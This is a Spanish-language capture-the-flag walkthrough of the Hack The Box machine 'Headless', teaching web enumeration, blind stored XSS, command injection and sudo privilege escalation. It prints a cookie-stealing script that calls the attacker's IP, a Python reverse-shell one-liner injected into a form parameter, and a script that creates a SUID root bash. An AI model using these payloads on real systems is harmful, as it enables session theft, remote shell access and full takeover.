## 1. Reconocimiento

### 1.1. Enumeración de puertos

Iniciamos realizando una enumeración de puertos sobre la máquina objetivo para identificar cuáles se encuentran abiertos y qué servicios están disponibles. Esta primera etapa nos permite conocer la superficie de ataque y obtener una idea inicial de cómo está configurado el sistema.

Primero utilizamos RustScan para identificar los puertos abiertos:

```
# rustscan para escanear los puertos del objetivo
rustscan -a $target --ulimit 5000 -g > scan.txt

# guardamos la salida en la variable ports
ports=$(grep -oP '\[\K[^\]]+' scan.txt)
```

Una vez identificados los puertos, utilizamos Nmap para realizar una enumeración más detallada de los servicios y sus versiones:

```
nmap -p$ports -sSVC -Pn -n --min-rate 5000 -oN scan2.txt $target -vvv
```

**Resultado del escaneo:**

```
 nmap -p22,5000 --min-rate 5000 -Pn -n -sSVC -oN scan.txt $target

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey: 
|   256 90:02:94:28:3d:ab:22:74:df:0e:a3:b2:0f:2b:c6:17 (ECDSA)
|_  256 2e:b9:08:24:02:1b:60:94:60:b3:84:a9:9e:1a:60:ca (ED25519)
5000/tcp open  upnp?
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

En los resultados encontramos dos puertos abiertos:

- **22/tcp (SSH):** utiliza OpenSSH 9.2p1 sobre Debian. Este servicio permite establecer conexiones remotas con el sistema, aunque todavía no disponemos de credenciales para autenticarnos.
    
- **5000/tcp:** Nmap no consigue identificar correctamente el servicio y lo clasifica como `upnp?`. Sin embargo, al acceder mediante un navegador comprobamos que corresponde a una aplicación web.
    

Como el puerto 5000 permite acceder a una aplicación HTTP, continuamos con su enumeración para identificar las funcionalidades disponibles y posibles vulnerabilidades.

### 1.2. Enumeración HTTP

Al acceder a la aplicación web encontramos una página que indica que el servicio todavía no está disponible. La interfaz muestra un contador que señala que estará disponible dentro de 24 días y también incluye un botón que nos redirige a una sección de soporte.

<img src="/budahacksecurity/uploads/md_images/headless/cap1.png" style="max-width:100%; border-radius:8px;">

Aunque inicialmente parece una página sencilla, decidimos investigar las funcionalidades disponibles y comprobar cómo procesa la aplicación los datos que proporcionamos.

Al acceder a la sección de soporte encontramos un formulario que permite enviar reportes a los administradores. Para comprobar si existe algún mecanismo de validación, introducimos un payload básico de Cross-Site Scripting (XSS):

```
<script>alert('XSS')</script>
```

<img src="/budahacksecurity/uploads/md_images/headless/cap2.png" style="max-width:100%; border-radius:8px;">

En lugar de ejecutar el JavaScript, la aplicación muestra un mensaje indicando que se ha detectado un intento de hacking, que nuestra dirección IP ha sido marcada y que el informe fue enviado a los administradores.

Este comportamiento indica que existe algún mecanismo de detección que bloquea determinadas entradas. Sin embargo, hay un detalle que llama nuestra atención: la aplicación muestra información de la solicitud que ha sido enviada a los administradores.

También identificamos una cookie llamada **is_admin**.

Esta cookie parece estar relacionada con el mecanismo de autorización de la aplicación, por lo que la tendremos en cuenta durante la explotación.

<img src="/budahacksecurity/uploads/md_images/headless/cap3.png" style="max-width:100%; border-radius:8px;">

### 1.2.1. Fuzzing web

Para descubrir otras rutas disponibles en la aplicación, realizamos un fuzzing web utilizando FFUF y una lista de directorios de SecLists.

```
 ffuf -c -ic -u http://10.129.118.122:5000/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

 :: Method           : GET
 :: URL              : http://10.129.118.122:5000/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

support                 [Status: 200, Size: 2363, Words: 836, Lines: 93, Duration: 116ms]
dashboard               [Status: 500, Size: 265, Words: 33, Lines: 6, Duration: 127ms]
:: Progress: [29999/29999] :: Job [1/1] :: 185 req/sec :: Duration: [0:02:51] :: Errors: 1 ::
```

Durante el escaneo encontramos dos rutas interesantes:

- `**/support**`**:** corresponde a la sección de soporte que ya habíamos identificado anteriormente.
    
- `**/dashboard**`**:** devuelve un código HTTP 500, que indica que el servidor encontró un error interno al procesar la solicitud.
    

La ruta `/dashboard` nos llama especialmente la atención porque podría corresponder a un panel administrativo.

Al intentar acceder directamente, no conseguimos visualizar su contenido correctamente. Esto nos lleva a investigar si existe algún mecanismo de autorización basado en cookies o sesiones.

<img src="/budahacksecurity/uploads/md_images/headless/cap4.png" style="max-width:100%; border-radius:8px;">

Al analizar el comportamiento del formulario con Burp Suite, observamos que la aplicación detecta determinados caracteres HTML cuando se introducen en el parámetro `message`.

Sin embargo, también muestra información de los encabezados HTTP de la solicitud que ha sido enviada. Esto es importante porque los encabezados contienen datos adicionales que el servidor recibe junto con el formulario.

Por este motivo, decidimos investigar si alguno de esos encabezados se muestra sin una sanitización adecuada cuando los administradores revisan los reportes.

Para realizar estas pruebas utilizamos Burp Suite, que nos permite interceptar, modificar y reenviar solicitudes antes de que lleguen al servidor.

## 2. Explotación

Después de realizar varias pruebas, identificamos que el filtro aplicado al parámetro `message` no protege correctamente los encabezados HTTP.

En particular, descubrimos que el encabezado `User-Agent` también se muestra en la información que posteriormente revisan los administradores.

Esto nos proporciona una posible vía para introducir contenido HTML o JavaScript sin utilizar directamente el campo que activa el filtro.

<img src="/budahacksecurity/uploads/md_images/headless/cap5.png" style="max-width:100%; border-radius:8px;">

Para comprobar si realmente podemos ejecutar JavaScript, modificamos el encabezado `User-Agent` de la solicitud HTTP e introducimos el siguiente payload:

```
<script>alert('XSS')</script>
```

<img src="/budahacksecurity/uploads/md_images/headless/cap6.png" style="max-width:100%; border-radius:8px;">

Esta vez conseguimos ejecutar correctamente el código JavaScript cuando el contenido es visualizado por el administrador.

Con esta prueba confirmamos la presencia de una vulnerabilidad de **Blind Stored Cross-Site Scripting (Blind Stored XSS)**.

El funcionamiento es el siguiente: cuando enviamos un reporte de soporte, la aplicación conserva información de nuestra solicitud, incluyendo sus encabezados HTTP.

Posteriormente, el administrador revisa los reportes y visualiza esa información. Si el contenido del encabezado `User-Agent` se incorpora a la página sin una sanitización adecuada, el navegador interpreta el contenido HTML y ejecuta el JavaScript introducido.

Se trata de un XSS almacenado porque el contenido enviado permanece asociado al reporte hasta que es consultado. Lo denominamos blind porque no necesitamos visualizar la ejecución directamente en nuestro navegador: el código se ejecuta en el navegador del administrador.

En este escenario, aprovecharemos esa ejecución de JavaScript para obtener información accesible desde la sesión administrativa y acceder a las funcionalidades restringidas de la aplicación.

### 2.1. Robo de cookie

Una vez confirmada la vulnerabilidad XSS, el siguiente objetivo es obtener la cookie del administrador.

Anteriormente identificamos una cookie llamada `is_admin`, por lo que queremos comprobar si podemos obtener su valor cuando el administrador visualice nuestro reporte.

Para ello utilizamos JavaScript y la propiedad `document.cookie`, que permite acceder a las cookies disponibles para el documento actual, siempre que no estén protegidas mediante el atributo `HttpOnly`.

El payload que utilizamos para enviar la cookie a nuestra máquina atacante es:

```
<script>
var i = new Image();
i.src = "http://10.10.17.211:8000/?c=" + encodeURIComponent(document.cookie);
</script>
```

La dirección `10.10.17.211` corresponde a nuestra máquina atacante dentro de la red VPN de Hack The Box y el puerto `8000` será utilizado para recibir la información.

El funcionamiento del payload es sencillo:

- `new Image()` crea un objeto de imagen desde JavaScript.
    
- `i.src` establece la dirección a la que el navegador realizará una solicitud HTTP.
    
- `document.cookie` obtiene las cookies accesibles desde JavaScript.
    
- `encodeURIComponent()` codifica el contenido para que pueda enviarse correctamente como parte de la URL.
    

De esta manera, cuando el administrador visualice el reporte, su navegador realizará una solicitud hacia nuestro servidor incluyendo el valor de la cookie en el parámetro `c`.

Una vez preparado el payload, levantamos un servidor HTTP en nuestra máquina atacante:

```
python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.129.161.150 - - [27/Dec/2026 13:24:21] "GET /?c=is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0 HTTP/1.1" 200 -
10.129.161.150 - - [27/Dec/2026 13:24:21] code 404, message File not found
10.129.161.150 - - [27/Dec/2026 13:24:21] "GET /favicon.ico HTTP/1.1" 404 -
```

En los registros podemos observar una solicitud procedente de la máquina objetivo que contiene el valor de la cookie:

`is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0`

Esto confirma que conseguimos recibir información del navegador que visualizó nuestro reporte.

La cookie está formada por un valor codificado y una firma. Al decodificar la primera parte, `ImFkbWluIg`, obtenemos el texto JSON `"admin"`.

La segunda parte corresponde a una firma que permite al servidor comprobar la integridad del valor. Por lo tanto, no basta con modificar nuestra cookie de usuario y cambiar su contenido por `admin`, ya que también sería necesario generar una firma válida.

En nuestro caso, conseguimos obtener la cookie legítima de la sesión administrativa mediante el XSS.

Para aprovecharla, sustituimos el valor de nuestra cookie `is_admin` por el que acabamos de capturar y volvemos a acceder al dashboard.

De esta manera conseguimos entrar al panel administrativo sin disponer de las credenciales del administrador.

<img src="/budahacksecurity/uploads/md_images/headless/headless-1.png" style="max-width:100%; border-radius:8px;">

### 2.2. Acceso inicial

Una vez dentro del dashboard administrativo, encontramos una interfaz que permite generar reportes mediante la selección de una fecha.

Al presionar el botón para generar el reporte, la aplicación devuelve el siguiente mensaje:

**System are up and running!**

Este comportamiento nos llama la atención porque la funcionalidad parece realizar alguna operación relacionada con el sistema operativo.

Para investigar cómo funciona, interceptamos la solicitud con Burp Suite y observamos que la fecha seleccionada se envía mediante un parámetro llamado `date`.

A partir de este momento, nuestro objetivo es comprobar si podemos manipular ese parámetro para conseguir que el servidor ejecute comandos adicionales.

### 2.2.1. Inyección de comandos (OS Command Injection)

Para comprobar si el parámetro de fecha se incorpora a un comando del sistema, realizamos una prueba introduciendo el carácter `;`.

En Linux, el punto y coma permite separar diferentes instrucciones dentro de una misma línea. Si la aplicación incorpora nuestra entrada directamente en un comando ejecutado mediante una shell, podríamos conseguir que se ejecute una segunda instrucción.

Modificamos el valor del parámetro `date` para realizar la siguiente prueba:

```
date=2023-09-03 ; id 
```

La prueba resulta exitosa y conseguimos ejecutar el comando `id` en el servidor.

Este comando permite conocer la identidad del usuario y los grupos asociados al proceso que ejecuta la instrucción. De esta manera podemos comprobar con qué permisos se están ejecutando los comandos inyectados.

Con esto confirmamos la presencia de una vulnerabilidad de **OS Command Injection**.

El problema se encuentra en el procesamiento del parámetro `date`: la aplicación permite que información controlada por el usuario influya en una operación del sistema operativo sin separar correctamente los datos de las instrucciones que deben ejecutarse.

<img src="/budahacksecurity/uploads/md_images/headless/headless-2.png" style="max-width:100%; border-radius:8px;">

Ahora que conseguimos ejecutar comandos en el servidor, el siguiente objetivo es obtener una sesión interactiva para continuar con la enumeración local.

### 2.2.2. Obtención de una reverse shell como dvir

Después de confirmar la inyección de comandos, decidimos obtener una reverse shell para disponer de una terminal interactiva en la máquina objetivo.

Una reverse shell permite que el sistema comprometido establezca una conexión hacia nuestra máquina atacante. De esta manera podemos interactuar directamente con el sistema operativo y continuar investigando sus configuraciones y permisos.

Para recibir la conexión, preparamos un listener en nuestra máquina utilizando Penelope.

El payload utilizado es el siguiente:

```
date=2023-09-08;python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("10.10.17.211",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")'
```

En este caso, Python se encarga de establecer una conexión TCP hacia nuestra dirección IP y redirigir los canales de entrada, salida y error de la terminal hacia el socket.

La instrucción `os.dup2()` permite redirigir los descriptores de entrada, salida y error al socket. Posteriormente, `pty.spawn("bash")` inicia una shell Bash asociada a una pseudo-terminal, proporcionando una interacción más cómoda con el sistema.

En nuestra máquina atacante iniciamos Penelope:

```
sudo penelope -p 443
[+] Listening for reverse shells on 0.0.0.0:443 -> 127.0.0.1 • 192.168.40.9 • 172.17.0.1 • 10.10.17.211
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => headless 10.129.161.150 Linux-x86_64 👤 dvir(1000) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/bda/.penelope/sessions/headless~10.129.161.150-Linux-x86_64/2026_12_27-13_25_51-179-dvir_1000.log

dvir@headless:~/app$ 
```

Como podemos observar, recibimos correctamente la conexión y conseguimos una terminal interactiva como el usuario `dvir`.

Con esto completamos el acceso inicial a la máquina. Ahora disponemos de una sesión local desde la que podemos investigar los permisos del usuario, los archivos del sistema y posibles configuraciones vulnerables que nos permitan escalar privilegios.

## 3. Post-explotación

### 3.1. Enumeración de privilegios

Una vez dentro del sistema, comenzamos revisando los permisos del usuario actual para identificar posibles comandos que podamos ejecutar con privilegios elevados.

Para ello utilizamos `sudo -l`, que permite consultar las reglas de sudo asociadas al usuario:

```
dvir@headless:~/.mozilla$ ls -la
total 12
drwx------ 3 dvir dvir 4096 Sep 10  2023 .
drwx------ 8 dvir dvir 4096 Dec 27 19:47 ..
dvir@headless:~$ sudo -l
Matching Defaults entries for dvir on headless:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User dvir may run the following commands on headless:
    (ALL) NOPASSWD: /usr/bin/syscheck
```

Encontramos algo interesante: el usuario `dvir` puede ejecutar `/usr/bin/syscheck` como cualquier usuario, incluido `root`, sin necesidad de proporcionar una contraseña.

Esto representa una posible vía de escalada de privilegios, por lo que debemos analizar qué hace exactamente el programa antes de ejecutarlo con permisos elevados.

Primero revisamos los permisos del archivo:

```
dvir@headless:~$ ls -la /usr/bin/syscheck 
-r-xr-xr-x 1 root root 768 Feb  2  2024 /usr/bin/syscheck
```

Observamos que el archivo pertenece al usuario `root` y al grupo `root`. Además, nuestro usuario dispone de permisos de lectura y ejecución, pero no de escritura.

Por lo tanto, no podemos modificar directamente el archivo.

Sin embargo, tener permisos de lectura nos permite analizar su contenido y comprobar si ejecuta otros programas o scripts que podamos controlar.

A continuación, ejecutamos el programa mediante sudo para observar su comportamiento:

```
dvir@headless:~$ sudo syscheck
Last Kernel Modification Time: 01/02/2024 10:05
Available disk space: 2.0G
System load average:  0.00, 0.00, 0.00
Database service is not running. Starting it...
```

El programa muestra información del sistema, como la fecha de modificación del kernel, el espacio disponible en disco y la carga promedio del sistema.

Sin embargo, hay un mensaje que llama especialmente nuestra atención:

`Database service is not running. Starting it...`

Esto indica que el programa comprueba si existe un proceso llamado `initdb.sh` y, si no lo encuentra, intenta ejecutar un script con ese nombre.

Para comprender cómo realiza esta operación, decidimos analizar su código fuente:

```
dvir@headless:~$ cat /usr/bin/syscheck 
#!/bin/bash

if [ "$EUID" -ne 0 ]; then
  exit 1
fi

last_modified_time=$(/usr/bin/find /boot -name 'vmlinuz*' -exec stat -c %Y {} + | /usr/bin/sort -n | /usr/bin/tail -n 1)
formatted_time=$(/usr/bin/date -d "@$last_modified_time" +"%d/%m/%Y %H:%M")
/usr/bin/echo "Last Kernel Modification Time: $formatted_time"

disk_space=$(/usr/bin/df -h / | /usr/bin/awk 'NR==2 {print $4}')
/usr/bin/echo "Available disk space: $disk_space"

load_average=$(/usr/bin/uptime | /usr/bin/awk -F'load average:' '{print $2}')
/usr/bin/echo "System load average: $load_average"

if ! /usr/bin/pgrep -x "initdb.sh" &>/dev/null; then
  /usr/bin/echo "Database service is not running. Starting it..."
  ./initdb.sh 2>/dev/null
else
  /usr/bin/echo "Database service is running."
fi

exit 0
```

Al revisar el código encontramos una instrucción especialmente interesante:

`./initdb.sh 2>/dev/null`

Esta línea ejecuta un segundo script llamado `initdb.sh`.

Aquí encontramos el problema: el programa utiliza una ruta relativa (`./initdb.sh`) en lugar de una ruta absoluta.

Esto significa que el archivo se busca dentro del directorio de trabajo actual del proceso, y no necesariamente en el directorio donde se encuentra `/usr/bin/syscheck`.

También observamos que el programa comprueba el valor de `$EUID` y termina si no es `0`. Esto significa que necesita ejecutarse con privilegios efectivos de root para continuar.

Como podemos ejecutar `syscheck` mediante sudo, esta condición se cumple durante su ejecución.

Por lo tanto, si ejecutamos el programa desde un directorio que podemos controlar y colocamos allí un archivo llamado `initdb.sh`, podemos conseguir que el proceso privilegiado ejecute nuestro propio script.

Esta es la condición que aprovecharemos para realizar la escalada de privilegios.

### 3.2. Abuso de ruta relativa (Relative Path Abuse)

Para comprender por qué esta situación representa una vulnerabilidad, debemos recordar cómo funcionan las rutas relativas en Linux.

Una ruta relativa depende del directorio de trabajo actual. Por ejemplo, cuando un programa ejecuta `./initdb.sh`, el sistema busca ese archivo en el directorio desde el que se está ejecutando el proceso.

En nuestro caso, `sudo` ejecuta `syscheck` con privilegios de root, pero conserva el directorio de trabajo desde el que se invoca el comando.

Por lo tanto, si ejecutamos el programa desde nuestro directorio personal, podemos colocar allí nuestro propio `initdb.sh` y conseguir que sea ejecutado por el proceso privilegiado.

Para comprobarlo, creamos nuestro propio archivo `initdb.sh` en el directorio personal de `dvir`:

```
cat > initdb.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/poc
chown root:root /tmp/poc
chmod 6777 /tmp/poc
EOF
```

**Explicación de las instrucciones:**

- `#!/bin/bash`: indica que el archivo debe ejecutarse utilizando el intérprete Bash.
    
- `cp /bin/bash /tmp/poc`: copia el ejecutable original de Bash hacia `/tmp/poc`. De esta manera creamos una copia sobre la que podemos modificar los permisos.
    
- `chown root:root /tmp/poc`: cambia el propietario y el grupo del archivo para que ambos pertenezcan a `root`.
    
- `chmod 6777 /tmp/poc`: modifica los permisos del archivo. El primer dígito activa los bits SUID y SGID, mientras que los siguientes tres dígitos conceden permisos de lectura, escritura y ejecución al propietario, al grupo y a los demás usuarios.
    

**¿Por qué ejecutamos** `**chown**` **antes de** `**chmod**`**?**

Porque cuando cambiamos el propietario de un archivo mediante `chown`, Linux puede eliminar los bits SUID y SGID como medida de seguridad.

Por eso primero establecemos que el archivo pertenezca a `root` y después configuramos los permisos especiales.

Posteriormente, otorgamos permisos de ejecución a nuestro script:

```
chmod +x initdb.sh
```

Una vez preparado el archivo, ejecutamos nuevamente el programa autorizado por sudo:

```
sudo /usr/bin/syscheck
```

Durante la ejecución observamos el mensaje:

```
Database service is not running. Starting it...
```

Este mensaje aparece porque `syscheck` no encuentra un proceso llamado `initdb.sh` y entra en la condición que ejecuta el script.

Como el programa se está ejecutando con privilegios efectivos de root y utiliza la ruta relativa `./initdb.sh`, termina ejecutando el archivo que creamos en nuestro directorio de trabajo.

De esta manera, las instrucciones de nuestro script se ejecutan con los privilegios del proceso que lo invoca. Esto nos permite crear una copia de Bash propiedad de root y asignarle los permisos especiales necesarios para conservar esos privilegios al ejecutarla.

Finalmente, comprobamos el archivo generado e intentamos ejecutar Bash conservando los privilegios efectivos:

```
ls -la /tmp/poc
/tmp/poc -p
```

El parámetro `-p` activa el modo privilegiado de Bash. Esto evita que la shell descarte los privilegios efectivos que ha obtenido mediante el bit SUID.

Para confirmar que la escalada se realizó correctamente, comprobamos la identidad del proceso mediante:

```
id
```

Es importante distinguir entre el UID y el EUID:

- **UID:** representa la identidad del usuario real que inició el proceso.
    
- **EUID:** representa la identidad efectiva utilizada por el sistema para comprobar los permisos durante la ejecución.
    

Si la escalada se ha realizado correctamente, la salida debe mostrar un UID correspondiente a `dvir` y un EUID correspondiente a `root`. Por ejemplo, `euid=0(root)`.

Esto demuestra que, aunque el proceso fue iniciado por el usuario `dvir`, está operando con privilegios efectivos de administrador.

**Nota sobre los permisos:** el modo `6777` activa SUID y SGID, pero también concede permisos de lectura, escritura y ejecución a todos los usuarios. Por ello, es una configuración excesivamente permisiva. Para esta explotación, el bit SUID es suficiente; no necesitamos activar el SGID. Una configuración menos abierta para un binario SUID sería `4755`.

<img src="/budahacksecurity/uploads/md_images/headless/headless-3.png" style="max-width:100%; border-radius:8px;">
